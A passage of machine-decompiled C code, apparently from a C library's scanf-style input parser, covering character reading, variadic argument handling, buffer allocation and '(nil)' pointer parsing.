                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                }
                local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                if (!bVar45) goto LAB_0042b278;
                local_598._0_4_ = uVar10;
                goto LAB_00426e7d;
              }
              uVar10 = uVar10 + 8;
              bVar45 = true;
              iVar13 = iVar13 + -1;
            } while (iVar13 != 0);
            local_598._0_4_ = uVar10;
            uVar11 = uVar10;
          }
LAB_0042b278:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
LAB_00426e7d:
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
          local_6e0 = (uint *******)*plVar21;
        }
        uVar11 = 0;
        if (local_6e0 == (uint *******)0x0) goto switchD_00423364_default;
      }
      else {
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
        }
        else {
          _local_598 = *local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          iVar13 = local_6a8 - 1;
          uVar11 = (uint)*(undefined8 *)*local_6f8;
          if (iVar13 != 0) {
            bVar45 = false;
            uVar10 = uVar11;
            do {
              if (0x2f < uVar10) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 != 1) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1) * 8);
                }
                local_598 = (undefined1  [8])*(undefined8 *)*local_6f8;
                if (!bVar45) goto LAB_00427fc4;
                local_598._0_4_ = uVar10;
                goto LAB_00426905;
              }
              uVar10 = uVar10 + 8;
              bVar45 = true;
              iVar13 = iVar13 + -1;
            } while (iVar13 != 0);
            local_598._0_4_ = uVar10;
            uVar11 = uVar10;
          }
LAB_00427fc4:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
LAB_00426905:
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
        }
        plVar21 = (long *)*plVar21;
        local_6a0 = plVar21;
        if (plVar21 == (long *)0x0) goto switchD_00423364_default;
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        *(undefined8 *)(puVar34 + -8) = 0x422e01;
        local_6e0 = (uint *******)FUN_0043c4b0(400);
        *plVar21 = (long)local_6e0;
        if (local_6e0 == (uint *******)0x0) {
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = -1;
          if ((local_690 & 0x2000) == 0) {
            iVar12 = local_68c;
          }
          goto switchD_00423364_default;
        }
        if (local_700 == (ulong *)0x0) {
LAB_0042599a:
          puVar27 = puVar34 + -0x120;
          *(undefined8 *)(puVar34 + -8) = *(undefined8 *)(puVar34 + -8);
          puVar22 = (ulong *)((ulong)(puVar34 + -0x111) & 0xfffffffffffffff0);
          puVar22[1] = (ulong)local_700;
          uVar15 = 1;
          *puVar22 = 0;
          uVar29 = 0;
          local_700 = puVar22;
        }
        else {
          uVar29 = *local_700;
          uVar15 = uVar29 + 1;
          puVar27 = puVar34;
          if (uVar29 == 0x20) goto LAB_0042599a;
        }
        uVar11 = 0;
        local_6e8 = (uint *******)0x64;
        *local_700 = uVar15;
        local_700[uVar29 + 2] = (ulong)local_6a0;
        puVar34 = puVar27;
        uVar38 = (uint)local_670;
      }
LAB_00422e60:
      if ((uint)local_650 == -1) {
LAB_004296ce:
        *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
        goto LAB_00427b09;
      }
    }
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
    }
    else {
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
      *(undefined8 *)(puVar34 + -8) = 0x427ae5;
      iVar12 = FUN_00430d40(pppppppuVar31);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      uVar38 = (uint)local_670;
      if (iVar12 == -1) {
LAB_00427b09:
        pppppppuVar41 = local_668;
        ppcVar43 = local_660;
        iVar12 = -1;
        if (local_68c != 0) {
          iVar12 = local_68c;
        }
        goto switchD_00423364_default;
      }
    }
    local_718 = (uint *******)local_598;
    auVar4._8_8_ = 0;
    auVar4._0_8_ = plStack_590;
    _local_598 = auVar4 << 0x40;
    if ((*(byte *)(local_680[0xd] + 1 + (long)(int)(uint)local_650 * 2) & 0x20) == 0) {
      local_688 = (uint *******)CONCAT44(local_688._4_4_,uVar38);
      local_678 = (uint *******)CONCAT44(local_678._4_4_,uVar11);
      local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,(char)(uVar11 >> 3));
      local_670 = (uint *******)local_58;
      uVar11 = (uint)local_650;
      do {
        pppppppuVar41 = local_6e0;
        if ((byte)local_6b0 == '\x01') {
          pppppppuVar41 = (uint *******)0x0;
        }
        while( true ) {
          pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
          local_58[0] = (undefined1)uVar11;
          *(undefined8 *)(puVar34 + -8) = 0x422f49;
          lVar40 = FUN_00455b80(pppppppuVar41,local_670,1);
          if (lVar40 != -2) break;
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            uVar11 = (uint)*(byte *)ppppppuVar17;
          }
          else {
            *(undefined8 *)(puVar34 + -8) = 0x422f65;
            uVar11 = FUN_00430d40(pppppppuVar31);
            if (uVar11 == 0xffffffff) {
              *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              goto switchD_00423364_default;
            }
          }
        }
        if (lVar40 != 1) {
          *(undefined4 *)(in_FS_OFFSET + -0x18) = 0x54;
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          goto switchD_00423364_default;
        }
        local_6e0 = (uint *******)((long)local_6e0 + 4);
        if ((((uint)local_678 == 0) && ((local_690 & 0x2100) != 0)) &&
           (lVar40 = (long)local_6e8 * 4, local_6e0 == (uint *******)(*local_6a0 + lVar40))) {
          *(undefined8 *)(puVar34 + -8) = 0x42b80f;
          lVar26 = FUN_0043cd50();
          if (lVar26 == 0) {
            *(undefined8 *)(puVar34 + -8) = 0x42b86e;
            lVar26 = FUN_0043cd50();
            if (lVar26 == 0) {
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              if ((local_690 & 0x2000) == 0) {
                lVar40 = *local_6a0;
                local_6a0 = (long *)0x0;
                *(undefined4 *)(lVar40 + -4 + (long)local_6e8 * 4) = 0;
                iVar12 = local_68c + 1;
              }
              else {
                local_68c = -1;
                iVar12 = local_68c;
              }
              goto switchD_00423364_default;
            }
            local_6e8 = (uint *******)((long)local_6e8 + 1);
            *local_6a0 = lVar26;
            local_6e0 = (uint *******)(lVar26 + lVar40);
          }
          else {
            *local_6a0 = lVar26;
            local_6e0 = (uint *******)(lVar26 + lVar40);
            local_6e8 = (uint *******)((long)local_6e8 * 2);
          }
        }
        pppppppuVar42 = pppppppuVar39;
        if (0 < (int)(uint)local_688) {
          iVar12 = (uint)local_688 + -1;
          local_688 = (uint *******)CONCAT44(local_688._4_4_,iVar12);
          if (iVar12 == 0) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
            uVar11 = (uint)local_678;
            goto joined_r0x0042add7;
          }
        }
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar11 = (uint)*(byte *)ppppppuVar17;
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x4282b5;
          uVar11 = FUN_00430d40();
          if (uVar11 == 0xffffffff) {
            local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
            local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
            uVar11 = (uint)local_678;
            goto joined_r0x0042add7;
          }
        }
      } while ((*(byte *)(local_680[0xd] + 1 + (long)(int)uVar11 * 2) & 0x20) == 0);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
      uVar11 = (uint)local_678;
    }
    *(undefined8 *)(puVar34 + -8) = 0x4286b8;
    FUN_00431cd0();
    pppppppuVar42 = pppppppuVar39;
joined_r0x0042add7:
    pppppppuVar30 = local_658;
    if (uVar11 == 0) {
LAB_004282e8:
      plVar21 = local_6a0;
      *(uint *)local_6e0 = 0;
      pppppppuVar39 = (uint *******)((long)local_6e0 + 4);
      if (((local_690 & 0x2100) != 0) &&
         ((uint *******)((long)pppppppuVar39 - *local_6a0 >> 2) != local_6e8)) {
        *(undefined8 *)(puVar34 + -8) = 0x428327;
        lVar40 = FUN_0043cd50();
        if (lVar40 != 0) {
          *plVar21 = lVar40;
        }
      }
LAB_0042832f:
      local_68c = local_68c + 1;
      local_6a0 = (long *)0x0;
      local_6e0 = pppppppuVar39;
      pppppppuVar30 = local_658;
    }
LAB_0042246e:
    local_658 = pppppppuVar30;
    uVar15 = 0;
    goto LAB_00422471;
  default:
    goto switchD_00423364_default;
  }
LAB_004238d7:
  ppppppuVar17 = pppppppuVar31[1];
  if (ppppppuVar17 < pppppppuVar31[2]) {
    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
    uVar11 = (uint)*(byte *)ppppppuVar17;
    local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
  }
  else {
    local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
    local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
    *(undefined8 *)(puVar34 + -8) = 0x424b8f;
    uVar11 = FUN_00430d40(pppppppuVar31);
    uVar15 = (ulong)local_678 & 0xffffffff;
    local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
    uVar38 = (uint)local_670;
    if (uVar11 == 0xffffffff) {
LAB_00423c71:
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (local_68c != 0) goto switchD_00423364_default;
      goto LAB_00423c81;
    }
  }
  pppppppuVar41 = local_468;
  pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 1);
  bVar45 = true;
  if ((uVar11 - 0x2b & 0xfffffffd) == 0) {
    uVar16 = local_478._0_8_;
    if (local_478._8_8_ == local_478._0_8_) {
      if ((uint *******)local_478._8_8_ != (uint *******)0x0) {
        local_688 = (uint *******)CONCAT44(local_688._4_4_,(int)uVar15);
        local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar38);
        local_6b0 = (uint *******)local_478._8_8_;
        *(undefined8 *)(puVar34 + -8) = 0x425cd7;
        local_678 = pppppppuVar42;
        cVar9 = FUN_0043e330(&local_468);
        uVar15 = (ulong)local_688 & 0xffffffff;
        pppppppuVar42 = local_678;
        uVar38 = (uint)local_670;
        if (cVar9 == '\0') {
          local_478 = (undefined1  [16])0x0;
        }
        else {
          local_478._8_8_ = (byte *)(local_460 + (long)local_468);
          local_478._0_8_ = (byte *)((long)local_468 + ((long)local_6b0 - (long)pppppppuVar41) + 1);
          *(byte *)((long)local_468 + ((long)local_6b0 - (long)pppppppuVar41)) = (byte)local_650;
        }
      }
    }
    else {
      local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
      *(byte *)uVar16 = (byte)local_650;
    }
    uVar11 = 0;
    if (-1 < (int)uVar38) {
      uVar11 = uVar38;
    }
    ppppppuVar17 = pppppppuVar31[1];
    if (ppppppuVar17 < pppppppuVar31[2]) {
      pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
      uVar38 = uVar11 - 1;
LAB_00423961:
      bVar45 = uVar38 != 0;
      pppppppuVar42 = (uint *******)((long)pppppppuVar39 + 2);
      goto LAB_0042396b;
    }
    local_688 = (uint *******)CONCAT44(local_688._4_4_,(int)uVar15);
    local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar11 - 1);
    *(undefined8 *)(puVar34 + -8) = 0x424dde;
    local_678 = pppppppuVar42;
    iVar12 = FUN_00430d40(pppppppuVar31);
    local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
    uVar15 = (ulong)local_688 & 0xffffffff;
    uVar38 = (uint)local_670;
    if (iVar12 != -1) goto LAB_00423961;
    local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
    pppppppuVar42 = local_678;
    if ((uint)local_688 == 0) {
      if ((local_690 & 0x400) != 0) goto LAB_00424e29;
      goto LAB_00425428;
    }
    if (((uint)local_688 == 10) && ((local_690 & 0x400) != 0)) goto LAB_00424e29;
LAB_0042542e:
    pppppppuVar39 = (uint *******)local_478._0_8_;
LAB_00423b15:
    if (pppppppuVar39 != (uint *******)0x0) {
LAB_00423b21:
      if (local_468 == pppppppuVar39) {
LAB_0042477a:
        if ((((local_690 & 0x1000) == 0) || (uVar38 < 5)) || ((uint)local_650 != 0x28)) {
LAB_004249c3:
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if ((uint)local_650 == 0xffffffff) goto switchD_00423364_default;
          goto LAB_004249e2;
        }
        lVar40 = local_680[0xe];
        ppppppuVar17 = pppppppuVar31[1];
        if (ppppppuVar17 < pppppppuVar31[2]) {
          pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
          uVar29 = (ulong)*(byte *)ppppppuVar17;
          local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
        }
        else {
          local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
          *(undefined8 *)(puVar34 + -8) = 0x426eeb;
          local_670 = pppppppuVar42;
          uVar11 = FUN_00430d40(pppppppuVar31);
          local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (uVar11 == 0xffffffff) goto switchD_00423364_default;
          uVar15 = (ulong)local_678 & 0xffffffff;
          uVar29 = (ulong)(uVar11 & 0xff);
          pppppppuVar42 = local_670;
        }
        if (*(int *)(lVar40 + uVar29 * 4) == 0x6e) {
          lVar40 = local_680[0xe];
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            uVar29 = (ulong)*(byte *)ppppppuVar17;
            local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
          }
          else {
            local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
            *(undefined8 *)(puVar34 + -8) = 0x427e64;
            local_670 = pppppppuVar42;
            uVar11 = FUN_00430d40(pppppppuVar31);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
            pppppppuVar41 = local_668;
            ppcVar43 = local_660;
            iVar12 = local_68c;
            if (uVar11 == 0xffffffff) goto switchD_00423364_default;
            uVar15 = (ulong)local_678 & 0xffffffff;
            uVar29 = (ulong)(uVar11 & 0xff);
            pppppppuVar42 = local_670;
          }
          if (*(int *)(lVar40 + uVar29 * 4) == 0x69) {
            lVar40 = local_680[0xe];
            ppppppuVar17 = pppppppuVar31[1];
            if (ppppppuVar17 < pppppppuVar31[2]) {
              pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
              uVar29 = (ulong)*(byte *)ppppppuVar17;
              local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
            }
            else {
              local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
              *(undefined8 *)(puVar34 + -8) = 0x427e29;
              local_670 = pppppppuVar42;
              uVar11 = FUN_00430d40(pppppppuVar31);
              local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
              pppppppuVar41 = local_668;
              ppcVar43 = local_660;
              iVar12 = local_68c;
              if (uVar11 == 0xffffffff) goto switchD_00423364_default;
              uVar15 = (ulong)local_678 & 0xffffffff;
              uVar29 = (ulong)(uVar11 & 0xff);
              pppppppuVar42 = local_670;
            }
            if (*(int *)(lVar40 + uVar29 * 4) == 0x6c) {
              ppppppuVar17 = pppppppuVar31[1];
              if (ppppppuVar17 < pppppppuVar31[2]) {
                pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
              }
              else {
                local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
                *(undefined8 *)(puVar34 + -8) = 0x427de3;
                local_670 = pppppppuVar42;
                iVar13 = FUN_00430d40(pppppppuVar31);
                uVar15 = (ulong)local_678 & 0xffffffff;
                local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar13);
                pppppppuVar42 = local_670;
                pppppppuVar41 = local_668;
                ppcVar43 = local_660;
                iVar12 = local_68c;
                if (iVar13 == -1) goto switchD_00423364_default;
              }
              pppppppuVar41 = local_468;
              if ((uint)local_650 == 0x29) {
                uVar16 = local_478._0_8_;
                pppppppuVar30 = (uint *******)local_478._8_8_;
                if (local_478._0_8_ != local_478._8_8_) {
                  local_478._0_8_ = local_478._0_8_ + 1;
                  *(byte *)uVar16 = 0x30;
                  pppppppuVar39 = (uint *******)local_478._0_8_;
LAB_0042489f:
                  pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 4);
                  goto LAB_00423b86;
                }
                pppppppuVar39 = (uint *******)local_478._0_8_;
                if ((uint *******)local_478._0_8_ == (uint *******)0x0) goto LAB_0042489f;
                local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
                *(undefined8 *)(puVar34 + -8) = 0x427d78;
                local_670 = pppppppuVar42;
                cVar9 = FUN_0043e330(&local_468);
                uVar15 = (ulong)local_678 & 0xffffffff;
                if (cVar9 != '\0') {
                  lVar40 = uVar16 - (long)pppppppuVar41;
                  pppppppuVar30 = (uint *******)(local_460 + (long)local_468);
                  pppppppuVar39 = (uint *******)((long)local_468 + lVar40 + 1);
                  local_478._8_8_ = pppppppuVar30;
                  local_478._0_8_ = pppppppuVar39;
                  *(byte *)((long)local_468 + lVar40) = 0x30;
                  pppppppuVar42 = local_670;
                  goto LAB_0042489f;
                }
                goto LAB_0042af1e;
              }
            }
          }
        }
LAB_004249e2:
        ppcVar43 = local_660;
        pppppppuVar41 = local_668;
        *(undefined8 *)(puVar34 + -8) = 0x4249f2;
        FUN_00431cd0(local_698,(uint)local_650 & 0xff);
        iVar12 = local_68c;
        goto switchD_00423364_default;
      }
      if ((long)pppppppuVar39 - (long)local_468 == 1) {
LAB_004249b4:
        if ((*(byte *)local_468 - 0x2b & 0xfd) == 0) goto LAB_004249c3;
      }
      if ((uint)local_650 == 0xffffffff) {
LAB_0042454d:
        uVar14 = (undefined4)uVar15;
        local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
        if ((uint *******)local_478._8_8_ == pppppppuVar39) goto LAB_00424564;
LAB_00423b92:
        local_478._0_8_ = (byte *)((long)pppppppuVar39 + 1);
        *(byte *)pppppppuVar39 = 0;
      }
      else {
        local_670 = (uint *******)((long)pppppppuVar42 + -1);
        local_678 = (uint *******)CONCAT44(local_678._4_4_,(int)uVar15);
        *(undefined8 *)(puVar34 + -8) = 0x423b6a;
        FUN_00431cd0(pppppppuVar31,(uint)local_650 & 0xff);
        uVar15 = (ulong)local_678 & 0xffffffff;
        pppppppuVar30 = (uint *******)local_478._8_8_;
        pppppppuVar42 = local_670;
        pppppppuVar39 = (uint *******)local_478._0_8_;
LAB_00423b86:
        uVar14 = (undefined4)uVar15;
        if (pppppppuVar39 != pppppppuVar30) goto LAB_00423b92;
        if (pppppppuVar30 == (uint *******)0x0) goto LAB_004244ea;
LAB_00424564:
        pppppppuVar41 = local_468;
        local_688 = (uint *******)CONCAT44(local_688._4_4_,uVar14);
        *(undefined8 *)(puVar34 + -8) = 0x424585;
        local_678 = pppppppuVar39;
        local_670 = pppppppuVar42;
        cVar9 = FUN_0043e330(&local_468);
        if (cVar9 == '\0') {
LAB_0042af1e:
          local_478 = (undefined1  [16])0x0;
          goto LAB_004244ea;
        }
        uVar15 = (ulong)local_688 & 0xffffffff;
        local_478._8_8_ = (byte *)(local_460 + (long)local_468);
        local_478._0_8_ = (byte *)((long)local_468 + ((long)local_678 - (long)pppppppuVar41) + 1);
        *(byte *)((long)local_468 + ((long)local_678 - (long)pppppppuVar41)) = 0;
        pppppppuVar42 = local_670;
      }
      uVar11 = local_690;
      if (local_478._0_8_ != 0) {
        local_670 = pppppppuVar42;
        if ((local_690 & 0x40) == 0) {
          *(undefined8 *)(puVar34 + -8) = 0x4248ad;
          uVar16 = FUN_0048eaf0(local_468,&local_640,uVar15,local_690 & 0x80);
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (local_468 == local_640) goto switchD_00423364_default;
          if ((local_690 & 8) == 0) {
            if ((local_690 & 1) != 0) {
              if (local_6a8 != 0) {
                uVar11 = (uint)*(undefined8 *)*local_6f8;
                _local_598 = *local_6f8;
                local_588._0_8_ = *(undefined8 *)local_6f8[1];
                iVar12 = local_6a8 - 1;
                if (iVar12 != 0) {
                  bVar45 = false;
                  uVar38 = uVar11;
                  do {
                    if (0x2f < uVar38) goto LAB_00425e62;
                    uVar38 = uVar38 + 8;
                    bVar45 = true;
                    iVar12 = iVar12 + -1;
                  } while (iVar12 != 0);
                  goto LAB_0042493d;
                }
                goto LAB_00426ea2;
              }
LAB_00423c20:
              if ((uint)local_600 < 0x30) {
                uVar15 = local_600 & 0xffffffff;
                local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                plVar21 = (long *)(uVar15 + local_5f0);
              }
              else {
                plVar21 = plStack_5f8;
                plStack_5f8 = plStack_5f8 + 1;
              }
              goto LAB_00423c41;
            }
            if ((local_690 & 4) != 0) {
              if (local_6a8 != 0) {
                auVar7 = *local_6f8;
                local_588._0_8_ = *(undefined8 *)local_6f8[1];
                local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
                iVar12 = local_6a8 - 1;
                uVar11 = local_598._0_4_;
                if (iVar12 != 0) {
                  uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
                  bVar45 = false;
                  do {
                    uVar38 = (uint)uVar15;
                    if (0x2f < uVar38) goto LAB_00427b32;
                    uVar38 = uVar38 + 8;
                    uVar15 = (ulong)uVar38;
                    bVar45 = true;
                    iVar12 = iVar12 + -1;
                  } while (iVar12 != 0);
                  goto LAB_00427b58;
                }
                goto LAB_00427b60;
              }
LAB_00425dab:
              uVar37 = (undefined2)uVar16;
              if ((uint)local_600 < 0x30) {
                uVar15 = local_600 & 0xffffffff;
                local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                plVar21 = (long *)(uVar15 + local_5f0);
              }
              else {
                plVar21 = plStack_5f8;
                plStack_5f8 = plStack_5f8 + 1;
              }
              puVar20 = (undefined2 *)*plVar21;
              goto LAB_00425dcf;
            }
            if ((local_690 & 0x200) != 0) {
              if (local_6a8 == 0) goto LAB_00427bd5;
              auVar7 = *local_6f8;
              local_588._0_8_ = *(undefined8 *)local_6f8[1];
              local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
              iVar12 = local_6a8 - 1;
              uVar11 = local_598._0_4_;
              if (iVar12 != 0) {
                uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
                bVar45 = false;
                do {
                  uVar38 = (uint)uVar15;
                  if (0x2f < uVar38) goto LAB_004281d6;
                  uVar38 = uVar38 + 8;
                  uVar15 = (ulong)uVar38;
                  bVar45 = true;
                  iVar12 = iVar12 + -1;
                } while (iVar12 != 0);
                goto LAB_004281fc;
              }
LAB_00428204:
              _local_598 = auVar7;
              uVar36 = (undefined1)uVar16;
              if (uVar11 < 0x30) {
                plVar21 = (long *)((ulong)uVar11 + local_588._0_8_);
                local_598._0_4_ = uVar11 + 8;
              }
              else {
                plVar21 = plStack_590;
                plStack_590 = plStack_590 + 1;
              }
              puVar27 = (undefined1 *)*plVar21;
              goto LAB_00427bf9;
            }
            if (local_6a8 == 0) goto LAB_00427b9c;
            auVar7 = *local_6f8;
            local_588._0_8_ = *(undefined8 *)local_6f8[1];
            local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
            iVar12 = local_6a8 - 1;
            uVar11 = local_598._0_4_;
            if (iVar12 != 0) {
              uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
              bVar45 = false;
              do {
                uVar38 = (uint)uVar15;
                if (0x2f < uVar38) goto LAB_00427f07;
                uVar38 = uVar38 + 8;
                uVar15 = (ulong)uVar38;
                bVar45 = true;
                iVar12 = iVar12 + -1;
              } while (iVar12 != 0);
              goto LAB_00427f2d;
            }
LAB_00427f35:
            _local_598 = auVar7;
            if (uVar11 < 0x30) {
              plVar21 = (long *)((ulong)uVar11 + local_588._0_8_);
              local_598._0_4_ = uVar11 + 8;
            }
            else {
              plVar21 = plStack_590;
              plStack_590 = plStack_590 + 1;
            }
            *(int *)*plVar21 = (int)uVar16;
            goto LAB_00423c47;
          }
        }
        else {
          *(undefined8 *)(puVar34 + -8) = 0x423be2;
          uVar16 = FUN_00420d60();
          pppppppuVar41 = local_668;
          ppcVar43 = local_660;
          iVar12 = local_68c;
          if (local_640 == local_468) goto switchD_00423364_default;
          if ((uVar11 & 8) == 0) {
            if ((local_690 & 1) == 0) {
              if ((local_690 & 4) == 0) {
                if ((local_690 & 0x200) == 0) {
                  if (local_6a8 != 0) {
                    auVar7 = *local_6f8;
                    local_588._0_8_ = *(undefined8 *)local_6f8[1];
                    local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
                    iVar12 = local_6a8 - 1;
                    uVar11 = local_598._0_4_;
                    if (iVar12 != 0) {
                      uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
                      bVar45 = false;
                      do {
                        uVar38 = (uint)uVar15;
                        if (0x2f < uVar38) goto LAB_00427f07;
                        uVar38 = uVar38 + 8;
                        uVar15 = (ulong)uVar38;
                        bVar45 = true;
                        iVar12 = iVar12 + -1;
                      } while (iVar12 != 0);
LAB_00427f2d:
                      _local_598 = auVar7;
                      local_598._0_4_ = uVar38;
                      uVar11 = uVar38;
                      auVar7 = _local_598;
                    }
                    goto LAB_00427f35;
                  }
LAB_00427b9c:
                  if ((uint)local_600 < 0x30) {
                    uVar15 = local_600 & 0xffffffff;
                    local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                    plVar21 = (long *)(uVar15 + local_5f0);
                  }
                  else {
                    plVar21 = plStack_5f8;
                    plStack_5f8 = plStack_5f8 + 1;
                  }
                  *(int *)*plVar21 = (int)uVar16;
                }
                else {
                  if (local_6a8 != 0) {
                    auVar7 = *local_6f8;
                    local_588._0_8_ = *(undefined8 *)local_6f8[1];
                    local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
                    iVar12 = local_6a8 - 1;
                    uVar11 = local_598._0_4_;
                    if (iVar12 != 0) {
                      uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
                      bVar45 = false;
                      do {
                        uVar38 = (uint)uVar15;
                        if (0x2f < uVar38) goto LAB_004281d6;
                        uVar38 = uVar38 + 8;
                        uVar15 = (ulong)uVar38;
                        bVar45 = true;
                        iVar12 = iVar12 + -1;
                      } while (iVar12 != 0);
LAB_004281fc:
                      _local_598 = auVar7;
                      local_598._0_4_ = uVar38;
                      uVar11 = uVar38;
                      auVar7 = _local_598;
                    }
                    goto LAB_00428204;
                  }
LAB_00427bd5:
                  uVar36 = (undefined1)uVar16;
                  if ((uint)local_600 < 0x30) {
                    uVar15 = local_600 & 0xffffffff;
                    local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
                    plVar21 = (long *)(uVar15 + local_5f0);
                  }
                  else {
                    plVar21 = plStack_5f8;
                    plStack_5f8 = plStack_5f8 + 1;
                  }
                  puVar27 = (undefined1 *)*plVar21;
LAB_00427bf9:
                  *puVar27 = uVar36;
                }
              }
              else {
                if (local_6a8 == 0) goto LAB_00425dab;
                auVar7 = *local_6f8;
                local_588._0_8_ = *(undefined8 *)local_6f8[1];
                local_598._0_4_ = (undefined4)*(ulong *)*local_6f8;
                iVar12 = local_6a8 - 1;
                uVar11 = local_598._0_4_;
                if (iVar12 != 0) {
                  uVar15 = *(ulong *)*local_6f8 & 0xffffffff;
                  bVar45 = false;
                  do {
                    uVar38 = (uint)uVar15;
                    if (0x2f < uVar38) goto LAB_00427b32;
                    uVar38 = uVar38 + 8;
                    uVar15 = (ulong)uVar38;
                    bVar45 = true;
                    iVar12 = iVar12 + -1;
                  } while (iVar12 != 0);
LAB_00427b58:
                  _local_598 = auVar7;
                  local_598._0_4_ = uVar38;
                  uVar11 = uVar38;
                  auVar7 = _local_598;
                }
LAB_00427b60:
                _local_598 = auVar7;
                uVar37 = (undefined2)uVar16;
                if (uVar11 < 0x30) {
                  plVar21 = (long *)((ulong)uVar11 + local_588._0_8_);
                  local_598._0_4_ = uVar11 + 8;
                }
                else {
                  plVar21 = plStack_590;
                  plStack_590 = plStack_590 + 1;
                }
                puVar20 = (undefined2 *)*plVar21;
LAB_00425dcf:
                *puVar20 = uVar37;
              }
            }
            else {
              if (local_6a8 == 0) goto LAB_00423c20;
